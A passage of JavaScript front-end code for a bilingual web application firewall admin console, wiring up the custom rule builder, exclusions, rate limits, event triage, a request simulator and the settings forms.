      <button type="button" class="ui-btn ui-btn--ghost ui-btn--sm" data-cond-remove>${escapeText(pickL("移除", "Remove"))}</button>
    </div>
  `;
  const fieldSel = $("[data-cond-field]", row);
  const hdrWrap = $(".waf-condition-row__header", row);
  fieldSel.addEventListener("change", () => {
    hdrWrap.hidden = fieldSel.value !== "header";
    updateCustomRulePreview();
  });
  row.addEventListener("input", updateCustomRulePreview);
  row.addEventListener("change", updateCustomRulePreview);
  $("[data-cond-remove]", row).addEventListener("click", () => {
    if ($$(".waf-condition-row", list).length > 1) {
      row.remove();
      updateCustomRulePreview();
    }
  });
  list.append(row);
};

const readCustomRuleForm = () => {
  const conditions = $$("#custom-conditions-list .waf-condition-row").map((row) => {
    const field = $("[data-cond-field]", row).value;
    const operator = $("[data-cond-op]", row).value;
    const value = $("[data-cond-value]", row).value;
    const header_name = field === "header" ? $("[data-cond-header]", row).value.trim() : "";
    const negate = Boolean($("[data-cond-negate]", row).checked);
    const raw = Boolean($("[data-cond-raw]", row).checked);
    const c = { field, operator, value };
    if (header_name) c.header_name = header_name;
    if (negate) c.negate = true;
    if (raw) c.raw = true;
    return c;
  });
  const action = $("#custom-action").value;
  const payload = {
    id: $("#custom-id").value.trim(),
    name: $("#custom-name").value.trim(),
    description: $("#custom-desc").value.trim(),
    enabled: Boolean($("#custom-enabled").checked),
    priority: Number($("#custom-priority").value) || 100,
    logic: $("#custom-logic").value || "all",
    action,
    conditions,
  };
  if (action === "score") {
    payload.score = Number($("#custom-score").value) || 5;
  }
  if (action === "allow_skip") {
    const groups = $$('#custom-skip-groups input[type="checkbox"]:checked').map((cb) => cb.value).sort();
    if (groups.length) payload.skip_groups = groups;
    const skipRuleId = $("#custom-skip-rule-id").value.trim();
    if (skipRuleId) payload.skip_rule_id = skipRuleId;
  }
  return payload;
};

const syncCustomActionFields = () => {
  const action = $("#custom-action")?.value || "deny";
  if ($("#custom-score-field")) $("#custom-score-field").hidden = action !== "score";
  if ($("#custom-skip-rule-field")) $("#custom-skip-rule-field").hidden = action !== "allow_skip";
  if ($("#custom-skip-groups-field")) $("#custom-skip-groups-field").hidden = action !== "allow_skip";
  updateCustomRulePreview();
};

const updateCustomRulePreview = () => {
  const box = $("#custom-rule-preview");
  if (!box) return;
  box.innerHTML = renderRulePillChainHTML(readCustomRuleForm());
};

const openCustomRuleDrawer = (rule = null) => {
  appState.editingRuleId = rule ? rule.id : "";
  const isEdit = Boolean(rule);
  if ($("#rule-dialog-title")) $("#rule-dialog-title").textContent = isEdit ? pickL("编辑自定义规则", "Edit Custom Rule") : pickL("新建自定义规则", "New Custom Rule");
  if ($("#custom-templates-wrap")) $("#custom-templates-wrap").hidden = isEdit;
  if ($("#custom-form-error")) $("#custom-form-error").hidden = true;

  const r = rule || RULE_TEMPLATES.blank;
  $("#custom-id").value = r.id || "";
  $("#custom-id").disabled = isEdit;
  $("#custom-name").value = r.name || "";
  $("#custom-desc").value = r.description || "";
  $("#custom-priority").value = String(r.priority ?? 100);
  $("#custom-enabled").checked = r.enabled !== false;
  $("#custom-logic").value = r.logic || "all";
  $$("[data-custom-logic]").forEach((btn) => {
    const active = btn.dataset.customLogic === (r.logic || "all");
    btn.classList.toggle("is-active", active);
    btn.setAttribute("aria-pressed", active ? "true" : "false");
  });
  $("#custom-action").value = r.action || "deny";
  $("#custom-score").value = String(r.score || 5);
  $("#custom-skip-rule-id").value = r.skip_rule_id || "";

  const skipSet = new Set(Array.isArray(r.skip_groups) ? r.skip_groups : []);
  const skipBox = $("#custom-skip-groups");
  if (skipBox) {
    skipBox.replaceChildren();
    CATEGORIES.forEach((cat) => {
      const label = document.createElement("label");
      label.className = "waf-toggle-pill";
      label.innerHTML = `<input type="checkbox" value="${escapeText(cat.key)}" ${skipSet.has(cat.key) ? "checked" : ""}/><span>${escapeText(pickL(cat.zh, cat.en))}</span>`;
      label.addEventListener("change", updateCustomRulePreview);
      skipBox.append(label);
    });
  }

  renderCustomRuleConditions(r.conditions);
  syncCustomActionFields();
  openModal($("#rule-dialog"));
};

const openExclusionModal = (item = null, prefill = null) => {
  appState.editingExclId = item ? item.id : "";
  const src = item || prefill || {};
  if ($("#exclusion-dialog-title")) {
    $("#exclusion-dialog-title").textContent = item ? pickL("编辑放行例外", "Edit Exclusion") : pickL("添加放行例外", "Add Exclusion");
  }
  if ($("#excl-form-error")) $("#excl-form-error").hidden = true;
  $("#excl-id").value = src.id || "";
  $("#excl-id").disabled = Boolean(item);
  $("#excl-rule-id").value = src.rule_id || "";
  $("#excl-rule-group").value = src.rule_group || "";
  $("#excl-method").value = src.method || "";
  const isExact = Boolean(src.path && !src.path_prefix);
  $("#excl-path-kind").value = isExact ? "path" : "path_prefix";
  $("#excl-path").value = isExact ? src.path : src.path_prefix || "";
  $("#excl-entry-id").value = src.entry_id || "";
  $("#excl-host").value = src.host || "";
  $("#excl-enabled").checked = src.enabled !== false;
  openModal($("#exclusion-dialog"));
};

const openRateRuleModal = (rule = null) => {
  appState.editingRateId = rule ? rule.id : "";
  const r = rule || {};
  if ($("#rate-rule-dialog-title")) {
    $("#rate-rule-dialog-title").textContent = rule ? pickL("编辑频控规则", "Edit Rate Rule") : pickL("添加频控规则", "Add Rate Rule");
  }
  if ($("#rr-form-error")) $("#rr-form-error").hidden = true;
  $("#rr-id").value = r.id || "";
  $("#rr-id").disabled = Boolean(rule);
  $("#rr-action").value = r.action || "deny";
  $("#rr-path-prefix").value = r.path_prefix || "";
  $("#rr-entry-id").value = r.entry_id || "";
  $("#rr-qps").value = String(r.qps ?? 10);
  $("#rr-burst").value = String(r.burst ?? 20);
  $("#rr-global-qps").value = String(r.global_qps ?? 0);
  $("#rr-global-burst").value = String(r.global_burst ?? 0);
  $("#rr-penalty").value = String(r.penalty_factor ?? 0);
  $("#rr-ban-durations").value = Array.isArray(r.ban_durations_sec) ? r.ban_durations_sec.join(", ") : "";
  $("#rr-enabled").checked = r.enabled !== false;

  const activeMethods = new Set(Array.isArray(r.methods) ? r.methods : r.method ? [r.method] : []);
  const box = $("#rr-methods");
  if (box) {
    box.replaceChildren();
    HTTP_METHODS.forEach((m) => {
      const label = document.createElement("label");
      label.className = "waf-toggle-pill";
      label.innerHTML = `<input type="checkbox" value="${m}" ${activeMethods.has(m) ? "checked" : ""}/><span>${m}</span>`;
      box.append(label);
    });
  }
  openModal($("#rate-rule-dialog"));
};

const openImportModal = (kind) => {
  appState.importKind = kind;
  if ($("#import-dialog-title")) {
    $("#import-dialog-title").textContent =
      kind === "exclusions" ? pickL("批量导入放行例外", "Bulk Import Exclusions") : pickL("批量导入自定义规则", "Bulk Import Custom Rules");
  }
  $("#import-json-input").value = "";
  $("#import-preview-box").hidden = true;
  $("#import-form-error").hidden = true;
  openModal($("#import-dialog"));
};

const renderPagination = (el, page, onPage) => {
  if (!el) return;
  const total = Number(page.total) || 0;
  const size = Number(page.page_size) || 20;
  const current = Number(page.page) || 1;
  const totalPages = Math.max(1, Math.ceil(total / size));
  if (total <= size && current === 1) {
    el.hidden = true;
    return;
  }
  el.hidden = false;
  el.innerHTML = `
    <span>${escapeText(pickL(`共 ${total} 条 · 第 ${current}/${totalPages} 页`, `${total} total · Page ${current}/${totalPages}`))}</span>
    <div class="ui-row">
      <button type="button" class="ui-btn ui-btn--secondary ui-btn--sm" data-pg-prev ${current <= 1 ? "disabled" : ""}>${escapeText(pickL("上一页", "Previous"))}</button>
      <button type="button" class="ui-btn ui-btn--secondary ui-btn--sm" data-pg-next ${current >= totalPages ? "disabled" : ""}>${escapeText(pickL("下一页", "Next"))}</button>
    </div>
  `;
  $("[data-pg-prev]", el)?.addEventListener("click", () => current > 1 && onPage(current - 1));
  $("[data-pg-next]", el)?.addEventListener("click", () => current < totalPages && onPage(current + 1));
};

// ============================================================================
// Workspace Refresh & Event Wiring
// ============================================================================

let refreshSequence = 0;
const refreshWorkspace = async () => {
  if (appState.writePending || appState.switchPending || window.WAFIPPanel?.busy) return;
  const seq = ++refreshSequence;
  if (!selectedAgentID) {
    showTopState("no-node");
    return;
  }
  setLoading(true, "正在刷新…");
  try {
    if (!await loadOverview() || seq !== refreshSequence) return;
    showTopState("ready");
    if (appState.view === "scope") await loadEntries();
    else if (appState.view === "rules") await loadActiveRulesSubtab();
    else if (appState.view === "ip") await openIPPanel({ force: true });
    else if (appState.view === "events") await loadEvents();
    else if (appState.view === "simulator") await loadEntries();
  } catch (err) {
    const copy = failureCopy(err);
    showTopState(copy.kind, copy);
  } finally {
    if (seq === refreshSequence) setLoading(false);
  }
};

const populateCategorySelects = () => {
  ["#exclusion-group-filter", "#event-category", "#excl-rule-group"].forEach((selId) => {
    const sel = $(selId);
    if (!sel) return;
    CATEGORIES.forEach((cat) => {
      const opt = document.createElement("option");
      opt.value = cat.key;
      opt.textContent = pickL(cat.zh, cat.en);
      sel.append(opt);
    });
  });
};

const bindEvents = () => {
  populateCategorySelects();

  // Dialog close buttons & confirm resolution
  $$("[data-dialog-close]").forEach((btn) => {
    btn.addEventListener("click", () => {
      const dialog = btn.closest("dialog");
      if (dialog === $("#confirm-dialog") && appState.confirmResolve) {
        const res = appState.confirmResolve;
        appState.confirmResolve = null;
        res(false);
      }
      closeModal(dialog);
    });
  });

  $("#confirm-dialog")?.addEventListener("close", (event) => {
    if (event.currentTarget.open) return;
    if (appState.confirmResolve) {
      const res = appState.confirmResolve;
      appState.confirmResolve = null;
      res(false);
    }
  });

  $("#confirm-accept")?.addEventListener("click", () => {
    if (!$("#confirm-dialog").open) return;
    if (appState.confirmResolve) {
      const res = appState.confirmResolve;
      appState.confirmResolve = null;
      res(true);
    }
    closeModal($("#confirm-dialog"));
  });

  $("#managed-more")?.addEventListener("click", (event) => {
    const button = event.currentTarget;
    button.setAttribute("aria-expanded", String(button.getAttribute("aria-expanded") !== "true"));
  });

  // Top Command Bar
  agentPicker.onChange = (nextId) => {
    if (appState.writePending || window.WAFIPPanel?.busy || appState.switchPending) {
      agentPicker.refresh(selectedAgentID);
      return;
    }
    if (nextId === selectedAgentID) return;
    cancelNodeReads();
    selectedAgentID = nextId;
    resetNodeData();
    showStatus("");
    showTopState("loading");
    const url = new URL(window.location.href);
    if (nextId) url.searchParams.set("agent_id", nextId);
    else url.searchParams.delete("agent_id");
    window.history?.replaceState?.(null, "", url.toString());
    refreshWorkspace();
  };

  $("#open-settings-btn")?.addEventListener("click", openSettingsDrawer);
  $("#refresh-state")?.addEventListener("click", refreshWorkspace);
  $("#app-unavailable-retry")?.addEventListener("click", start);
  $("#app-denied-retry")?.addEventListener("click", start);

  // Main Tabs
  $$('#waf-primary-tabs [role="tab"]').forEach((tab) => {
    tab.addEventListener("click", () => switchView(tab.dataset.view));
  });

  // Overview actions
  for (const kind of ["web", "ip"]) {
    $("#" + kind + "-switch")?.addEventListener("click", () => toggleStage(kind));
  }
  $("#stage-reenable")?.addEventListener("click", () => toggleStage(stageForView()));
  $("#view-ip")?.addEventListener("ip-busy", renderSwitches);
  $("#event-to-ip")?.addEventListener("click", () => {
    const address = appState.currentEvent?.source_address?.trim();
    if (!window.WAFIPPanel?.validAddress(address)) return;
    closeModal($("#event-dialog"));
    switchView("ip", { skipFetch: true });
    openIPPanel({ address });
  });
  $("#overview-view-all-events")?.addEventListener("click", () => jumpToEvents({}));

  $$("[data-jump-event-mode]").forEach((btn) => {
    btn.addEventListener("click", () => jumpToEvents({ mode: btn.dataset.jumpEventMode }));
  });

  $$("[data-insight-dim]").forEach((btn) => {
    btn.addEventListener("click", () => {
      appState.insightDim = btn.dataset.insightDim;
      $$("[data-insight-dim]").forEach((b) => {
        const active = b === btn;
        b.classList.toggle("is-active", active);
        b.setAttribute("aria-pressed", active ? "true" : "false");
      });
      renderInsights();
    });
  });

  // Scope filters & batch actions
  $("#entry-query")?.addEventListener(
    "input",
    debounce(() => {
      appState.entryFilter.q = $("#entry-query").value.trim();
      appState.entryFilter.page = 1;
      loadEntries();
    }),
  );

  $("#entry-mode-filter")?.addEventListener("change", (event) => {
    appState.entryFilter.mode = event.currentTarget.value;
    appState.entryFilter.page = 1;
    loadEntries();
  });

  $("#entries-all-observe")?.addEventListener("click", () => quickSwitchEntryMode(null, "observe"));
  $("#entries-all-deny")?.addEventListener("click", () => quickSwitchEntryMode(null, "deny"));

  // Rules sub-tabs & contextual primary button
  $$('#waf-rules-tabs [role="tab"]').forEach((tab) => {
    tab.addEventListener("click", () => switchRulesSubtab(tab.dataset.rulesTab));
  });
  $("#rules-primary-add")?.addEventListener("click", () => {
    if (appState.rulesTab === "exclusions") openExclusionModal(null);
    else if (appState.rulesTab === "ratelimit") openRateRuleModal(null);
    else openCustomRuleDrawer(null);
  });

  // Managed rules filters
  $("#managed-clear-cat")?.addEventListener("click", () => {
    appState.managed.category = "";
    appState.managed.page = 1;
    loadManagedRules();
  });
  $("#managed-query")?.addEventListener(
    "input",
    debounce(() => {
      appState.managed.q = $("#managed-query").value.trim();
      appState.managed.page = 1;
      loadManagedRules();
    }),
  );
  ["profile", "target", "enabled"].forEach((key) => {
    $(`#managed-${key}`)?.addEventListener("change", () => {
      appState.managed[key] = $(`#managed-${key}`).value;
      appState.managed.page = 1;
      loadManagedRules();
    });
  });
  $("#managed-overridden-only")?.addEventListener("change", () => {
    appState.managed.overridden = Boolean($("#managed-overridden-only").checked);
    appState.managed.page = 1;
    loadManagedRules();
  });

  // Custom rules toolbar & bulk actions
  $("#custom-query")?.addEventListener(
    "input",
    debounce(() => {
      appState.custom.q = $("#custom-query").value.trim();
      appState.custom.page = 1;
      loadCustomRules();
    }),
  );
  $("#custom-action-filter")?.addEventListener("change", () => {
    appState.custom.action = $("#custom-action-filter").value;
    appState.custom.page = 1;
    loadCustomRules();
  });
  $("#custom-enabled-filter")?.addEventListener("change", () => {
    appState.custom.enabled = $("#custom-enabled-filter").value;
    appState.custom.page = 1;
    loadCustomRules();
  });
  $("#add-rule")?.addEventListener("click", () => openCustomRuleDrawer(null));
  $("#custom-empty-add")?.addEventListener("click", () => openCustomRuleDrawer(null));
  $("#custom-import-btn")?.addEventListener("click", () => openImportModal("rules"));
  $("#custom-export-btn")?.addEventListener("click", () => exportJSON("api/rules/export", "waf-custom-rules.json"));

  $("#custom-select-all")?.addEventListener("change", () => {
    const checked = $("#custom-select-all").checked;
    appState.custom.selected.clear();
    $$("#custom-list [data-custom-check]").forEach((cb) => {
      cb.checked = checked;
      if (checked) appState.custom.selected.add(cb.dataset.customCheck);
    });
    updateBulkBar("custom");
  });
  $("#custom-bulk-enable")?.addEventListener("click", () => runBulkAction("rules", "enable"));
  $("#custom-bulk-disable")?.addEventListener("click", () => runBulkAction("rules", "disable"));
  $("#custom-bulk-delete")?.addEventListener("click", () => runBulkAction("rules", "delete"));

  // Exclusions toolbar & bulk actions
  $("#exclusion-query")?.addEventListener(
    "input",
    debounce(() => {
      appState.exclusions.q = $("#exclusion-query").value.trim();
      appState.exclusions.page = 1;
      loadExclusions();
    }),
  );
  $("#exclusion-group-filter")?.addEventListener("change", () => {
    appState.exclusions.rule_group = $("#exclusion-group-filter").value;
    appState.exclusions.page = 1;
    loadExclusions();
  });
  $("#exclusion-entry-filter")?.addEventListener(
    "input",
    debounce(() => {
      appState.exclusions.entry_id = $("#exclusion-entry-filter").value.trim();
      appState.exclusions.page = 1;
      loadExclusions();
    }),
  );
  $("#add-exclusion")?.addEventListener("click", () => openExclusionModal(null));
  $("#exclusion-empty-add")?.addEventListener("click", () => openExclusionModal(null));
  $("#exclusion-import-btn")?.addEventListener("click", () => openImportModal("exclusions"));
  $("#exclusion-export-btn")?.addEventListener("click", () => exportJSON("api/exclusions/export", "waf-exclusions.json"));

  $("#exclusion-select-all")?.addEventListener("change", () => {
    const checked = $("#exclusion-select-all").checked;
    appState.exclusions.selected.clear();
    $$("#exclusion-list [data-excl-check]").forEach((cb) => {
      cb.checked = checked;
      if (checked) appState.exclusions.selected.add(cb.dataset.exclCheck);
    });
    updateBulkBar("exclusion");
  });
  $("#exclusion-bulk-enable")?.addEventListener("click", () => runBulkAction("exclusions", "enable"));
  $("#exclusion-bulk-disable")?.addEventListener("click", () => runBulkAction("exclusions", "disable"));
  $("#exclusion-bulk-delete")?.addEventListener("click", () => runBulkAction("exclusions", "delete"));

  // Rate Rules, Adaptive Ban & Bans
  $("#rate-rule-entry-filter")?.addEventListener(
    "input",
    debounce(() => {
      appState.rateRules.entry_id = $("#rate-rule-entry-filter").value.trim();
      loadRateLimitsAndBans();
    }),
  );
  $("#add-rate-rule")?.addEventListener("click", () => openRateRuleModal(null));
  $("#refresh-bans")?.addEventListener("click", loadBansOnly);

  $("#adaptive-ban-form")?.addEventListener("input", () => {
    appState.rateRules.dirty = true;
    if ($("#ab-dirty-badge")) $("#ab-dirty-badge").hidden = false;
  });
  $$("[data-ab-preset]").forEach((btn) => {
    btn.addEventListener("click", () => {
      $("#ab-durations").value = btn.dataset.abPreset;
      appState.rateRules.dirty = true;
      if ($("#ab-dirty-badge")) $("#ab-dirty-badge").hidden = false;
    });
  });
  $("#adaptive-ban-form")?.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    if (controlsLocked) return;
    const durations = $("#ab-durations")
      .value.split(",")
      .map((s) => Number(s.trim()))
      .filter((n) => Number.isFinite(n) && n > 0)
      .slice(0, 4);
    try {
      await apiJSON("api/adaptive-ban", {
        method: "PUT",
        body: {
          enabled: Boolean($("#ab-enabled").checked),
          window_sec: Number($("#ab-window").value) || 60,
          score_threshold: Number($("#ab-score-threshold").value) || 0,
          violation_threshold: Number($("#ab-violation-threshold").value) || 0,
          slowdown_factor: Number($("#ab-slowdown").value) || 0,
          ban_durations_sec: durations,
        },
      });
      appState.rateRules.dirty = false;
      if ($("#ab-dirty-badge")) $("#ab-dirty-badge").hidden = true;
      showStatus("动态封禁设置已保存。", "success");
    } catch (err) {
      showStatus(err.message || "请求失败", "danger");
    }
  });

  // Events Triage
  $("#events-bans-link")?.addEventListener("click", () => {
    switchView("rules", { skipFetch: true });
    switchRulesSubtab("ratelimit");
  });
  $$("#event-mode-pills [data-event-mode]").forEach((btn) => {
    btn.addEventListener("click", () => {
      appState.events.mode = btn.dataset.eventMode;
      appState.events.cursorStack = [""];
      appState.events.cursorIndex = 0;
      syncEventModePills();
      loadEvents();
    });
  });
  const onEventFilterInput = debounce(() => {
    const ev = appState.events;
    ev.q = $("#event-query")?.value.trim() || "";
    ev.path = $("#event-path")?.value.trim() || "";
    ev.rule_id = $("#event-rule-id")?.value.trim() || "";
    ev.source = $("#event-source")?.value.trim() || "";
    ev.cursorStack = [""];
    ev.cursorIndex = 0;
    loadEvents();
  });
  ["#event-query", "#event-path", "#event-rule-id", "#event-source"].forEach((id) => {
    $(id)?.addEventListener("input", onEventFilterInput);
  });
  ["#event-since", "#event-category"].forEach((id) => {
    $(id)?.addEventListener("change", () => {
      appState.events.since = $("#event-since")?.value || "";
      appState.events.category = $("#event-category")?.value || "";
      appState.events.cursorStack = [""];
      appState.events.cursorIndex = 0;
      loadEvents();
    });
  });
  $("#event-adv-toggle")?.addEventListener("click", () => {
    const panel = $("#event-adv-panel");
    const btn = $("#event-adv-toggle");
    if (!panel || !btn) return;
    panel.hidden = !panel.hidden;
    btn.setAttribute("aria-expanded", panel.hidden ? "false" : "true");
    btn.textContent = panel.hidden ? "高级筛选" : "收起筛选";
  });
  $("#event-filter-reset")?.addEventListener("click", () => {
    const ev = appState.events;
    ev.mode = "";
    ev.q = "";
    ev.since = "";
    ev.path = "";
    ev.category = "";
    ev.rule_id = "";
    ev.source = "";
    ev.cursorStack = [""];
    ev.cursorIndex = 0;
    syncEventFilterInputs();
    loadEvents();
  });

  // Event Detail Triage Footer
  $("#event-replay-sim")?.addEventListener("click", () => {
    const ev = appState.currentEvent;
    if (!ev) return;
    const rawPath = ev.path || "/";
    const qIdx = rawPath.indexOf("?");
    fillSimulator({
      method: ev.method || "GET",
      host: ev.site || "",
      source_ip: ev.source_address || "",
      path: qIdx >= 0 ? rawPath.slice(0, qIdx) : rawPath,
      query: qIdx >= 0 ? rawPath.slice(qIdx + 1) : "",
      headers: "",
      body: "",
      body_truncated: false,
    });
    closeModal($("#event-dialog"));
    switchView("simulator");
    showStatus("已将事件请求载入模拟调试器。", "info");
  });

  $("#event-exclusion-toggle")?.addEventListener("click", () => {
    setEventExclusionsOpen($("#event-exclusion-options").hidden);
  });
  $("#event-dialog")?.addEventListener("cancel", (event) => {
    if ($("#event-exclusion-options").hidden) return;
    event.preventDefault();
    setEventExclusionsOpen(false);
    $("#event-exclusion-toggle").focus();
  });
  const openExclusionFromEvent = (scope) => {
    const ev = appState.currentEvent;
    if (!ev) return;
    const excl = eventDetailExclusionState(ev);
    const prefill = {
      host: ev.site || "",
      path_prefix: excl.prefillPath || "",
      enabled: true,
    };
    if (scope === "rule") prefill.rule_id = ev.rule_id || "";
    else if (scope === "group") prefill.rule_group = ev.category || "";
    else if (scope === "path") prefill.rule_id = "*";
    closeModal($("#event-dialog"));
    openExclusionModal(null, prefill);
  };
  $("#event-create-exclusion")?.addEventListener("click", () => openExclusionFromEvent("rule"));
  $("#event-exclude-group")?.addEventListener("click", () => openExclusionFromEvent("group"));
  $("#event-exclude-path")?.addEventListener("click", () => openExclusionFromEvent("path"));

  // Simulator
  $("#sim-parse-toggle")?.addEventListener("click", () => {
    const panel = $("#sim-curl-panel");
    const btn = $("#sim-parse-toggle");
    if (!panel || !btn) return;
    panel.hidden = !panel.hidden;
    btn.setAttribute("aria-expanded", panel.hidden ? "false" : "true");
    if (!panel.hidden) $("#sim-curl-input")?.focus();
  });
  $("#sim-curl-cancel")?.addEventListener("click", () => {
    $("#sim-curl-panel").hidden = true;
    $("#sim-parse-toggle").setAttribute("aria-expanded", "false");
  });
  $("#sim-curl-apply")?.addEventListener("click", () => {
    const parsed = parseCurlOrHttp($("#sim-curl-input")?.value || "");
    if (!parsed) {
      showStatus("未能识别有效的 cURL 或 HTTP 请求内容。", "warning");
      return;
    }
    fillSimulator(parsed);
    $("#sim-curl-panel").hidden = true;
    $("#sim-parse-toggle").setAttribute("aria-expanded", "false");
    showStatus("已解析并填充请求参数。", "success");
  });
  $$("[data-sim-preset]").forEach((btn) => {
    btn.addEventListener("click", () => {
      const preset = SIM_PRESETS[btn.dataset.simPreset];
      if (preset) fillSimulator(preset);
    });
  });
  $("#sim-clear")?.addEventListener("click", () => {
    cancelRead("simulate");
    appState.simRequest = null;
    $("#sim-curl-input").value = "";
    $("#sim-result").replaceChildren();
    fillSimulator({ method: "GET", host: "", source_ip: "", path: "/", query: "", headers: "", body: "", body_truncated: false });
    appState.simResult = null;
    renderSimResult();
  });
  $("#sim-form")?.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    const submitBtn = $("#sim-submit");
    if (submitBtn) {
      submitBtn.disabled = true;
      submitBtn.textContent = "正在模拟…";
    }
    const payload = {
      agent_id: selectedAgentID,
      entry_id: $("#sim-entry")?.value || "",
      method: $("#sim-method")?.value || "GET",
      host: $("#sim-host")?.value.trim() || "",
      source_ip: $("#sim-source-ip")?.value.trim() || "",
      path: $("#sim-path")?.value.trim() || "/",
      query: $("#sim-query")?.value.trim() || "",
      headers: $("#sim-headers")?.value || "",
      body: $("#sim-body")?.value || "",
      body_truncated: Boolean($("#sim-truncated")?.checked),
    };
    appState.simRequest = payload;
    try {
      await readLatest("simulate", "api/simulate", (data) => {
        appState.simResult = data;
        renderSimResult();
      }, (err) => showStatus(err.message || "请求失败", "danger"), { method: "POST", body: payload });
    } catch (err) {
      showStatus(err.message || "请求失败", "danger");
    } finally {
      if (submitBtn) {
        submitBtn.disabled = false;
        submitBtn.textContent = "运行模拟调试";
      }
    }
  });

  // Settings Drawer Form
  $("#settings-drawer")?.addEventListener("close", (event) => {
    if (!event.currentTarget.open) cancelRead("preset-preview");
  });
  $("#global-settings-form")?.addEventListener("input", () => {
    appState.settingsDirty = true;
    if ($("#settings-dirty-badge")) $("#settings-dirty-badge").hidden = false;
  });
  $("#global-settings-form")?.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    if (!$("#settings-drawer").open || !appState.settings || $("#save-global-settings").disabled) return;
    cancelRead("preset-preview");
    const btn = $("#save-global-settings");
    if (btn) btn.disabled = true;
    const statusCode = Number($("#cfg-block-status").value) || 0;
    const msg = $("#cfg-block-message").value.trim();
    const body = {
      default_mode: $("#cfg-default-mode").value,
      profile: $("#cfg-profile").value,
      anomaly_threshold: Number($("#cfg-threshold").value) || 0,
      body_inspect_max_bytes: Number($("#cfg-body-bytes").value) || 8192,
      body_truncated_action: $("#cfg-body-trunc").value,
      block_response: statusCode || msg ? { status_code: statusCode, message: msg } : null,
    };
    try {
      await apiJSON("api/settings", { method: "PUT", body });
      closeModal($("#settings-drawer"));
      showStatus("全局策略已保存。", "success");
      await loadOverview();
    } catch (err) {
      showStatus(err.message || "请求失败", "danger");
    } finally {
      if (btn) btn.disabled = false;
      syncWriteControls();
    }
  });

  // Entry Overlay Drawer Form & Links
  $("#overlay-form")?.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    const entry = appState.editingEntry;
    if (!entry || !selectedAgentID || $("#ov-save-btn").disabled) return;
    const disabled_groups = $$('#ov-disabled-groups input[type="checkbox"]:checked').map((cb) => cb.value);
    const statusCode = Number($("#ov-block-status").value) || 0;
    const msg = $("#ov-block-message").value.trim();
    const payload = buildOverlayPayload({
      mode: $("#ov-mode").value,
      profile: $("#ov-profile").value,
      anomaly_threshold: Number($("#ov-threshold").value) || 0,
      body_inspect_max_bytes: Number($("#ov-body-bytes").value) || 0,
      body_truncated_action: $("#ov-body-trunc").value,
      disabled_groups,
      block_response: statusCode || msg ? { status_code: statusCode, message: msg } : null,
    });
    try {
      await apiJSON(`api/entries/${encodeURIComponent(entry.rule_ref)}/overlay?agent_id=${encodeURIComponent(selectedAgentID)}`, {
        method: "PUT",
        body: { agent_id: selectedAgentID, overlay: payload },
      });
      closeModal($("#overlay-dialog"));
      showStatus("站点覆盖配置已保存。", "success");
      await Promise.all([loadEntries(), loadOverview()]);
    } catch (err) {
      showStatus(err.message || "请求失败", "danger");
    }
  });

  $("#ov-reset-btn")?.addEventListener("click", async () => {
    const entry = appState.editingEntry;
    if (!entry || !selectedAgentID) return;
    const ok = await confirmAction({
      title: "确认恢复继承全局",
      desc: "将清空该站点的全部独立覆盖项并恢复继承全局策略。",
      acceptLabel: "恢复继承全局",
      danger: true,
    });
    if (!ok) return;
    try {
      await apiJSON(`api/entries/${encodeURIComponent(entry.rule_ref)}/overlay?agent_id=${encodeURIComponent(selectedAgentID)}`, {
        method: "PUT",
        body: { agent_id: selectedAgentID, reset: true, overlay: {} },
      });
      closeModal($("#overlay-dialog"));
      showStatus("已清除站点覆盖，恢复继承全局策略。", "success");
      await Promise.all([loadEntries(), loadOverview()]);
    } catch (err) {
      showStatus(err.message || "请求失败", "danger");
    }
  });

  $("#ov-jump-exclusions")?.addEventListener("click", () => {
    const entry = appState.editingEntry;
    closeModal($("#overlay-dialog"));
    appState.exclusions.entry_id = entry ? entry.rule_ref : "";
    if ($("#exclusion-entry-filter")) $("#exclusion-entry-filter").value = appState.exclusions.entry_id;
    switchView("rules", { skipFetch: true });
    switchRulesSubtab("exclusions");
  });

  $("#ov-jump-ratelimit")?.addEventListener("click", () => {
    const entry = appState.editingEntry;
    closeModal($("#overlay-dialog"));
    appState.rateRules.entry_id = entry ? entry.rule_ref : "";
    if ($("#rate-rule-entry-filter")) $("#rate-rule-entry-filter").value = appState.rateRules.entry_id;
    switchView("rules", { skipFetch: true });
    switchRulesSubtab("ratelimit");
  });

  // Custom Rule Builder
  $$("[data-rule-template]").forEach((btn) => {
    btn.addEventListener("click", () => {
      const tpl = RULE_TEMPLATES[btn.dataset.ruleTemplate];
      if (!tpl) return;
      $("#custom-id").value = tpl.id || "";
      $("#custom-name").value = tpl.name || "";
      $("#custom-priority").value = String(tpl.priority ?? 100);
      $("#custom-logic").value = tpl.logic || "all";
      $$("[data-custom-logic]").forEach((b) => {
        const active = b.dataset.customLogic === (tpl.logic || "all");
        b.classList.toggle("is-active", active);
        b.setAttribute("aria-pressed", active ? "true" : "false");
      });
      $("#custom-action").value = tpl.action || "deny";
      renderCustomRuleConditions(tpl.conditions);
      syncCustomActionFields();
    });
  });

  $$("[data-custom-logic]").forEach((btn) => {
    btn.addEventListener("click", () => {
      $("#custom-logic").value = btn.dataset.customLogic;
      $$("[data-custom-logic]").forEach((b) => {
        const active = b === btn;
        b.classList.toggle("is-active", active);
        b.setAttribute("aria-pressed", active ? "true" : "false");
      });
      updateCustomRulePreview();
    });
  });

  $("#custom-action")?.addEventListener("change", syncCustomActionFields);
  $("#custom-score")?.addEventListener("input", updateCustomRulePreview);
  $("#add-condition-btn")?.addEventListener("click", () => {
    addConditionRow();
    updateCustomRulePreview();
  });

  $("#custom-rule-form")?.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    if (controlsLocked) return;
    const errEl = $("#custom-form-error");
    const payload = readCustomRuleForm();
    if (!/^[a-z][a-z0-9-]{0,47}$/.test(payload.id)) {
      errEl.textContent = pickL("规则 ID 需以小写字母开头，仅含小写字母、数字和连字符。", "Rule ID must start with a lowercase letter and use only a-z, 0-9, and hyphens.");
      errEl.hidden = false;
      return;
    }
    if (!payload.conditions.length || payload.conditions.some((c) => !String(c.value || "").trim())) {
      errEl.textContent = pickL("请为每条匹配条件填写有效匹配值。", "Provide a valid match value for every condition.");
      errEl.hidden = false;
      return;
    }
    errEl.hidden = true;
    try {
      if (appState.editingRuleId) {
        await apiJSON(`api/rules/${encodeURIComponent(appState.editingRuleId)}`, { method: "PUT", body: payload });
      } else {
        await apiJSON("api/rules", { method: "POST", body: payload });
      }
      closeModal($("#rule-dialog"));
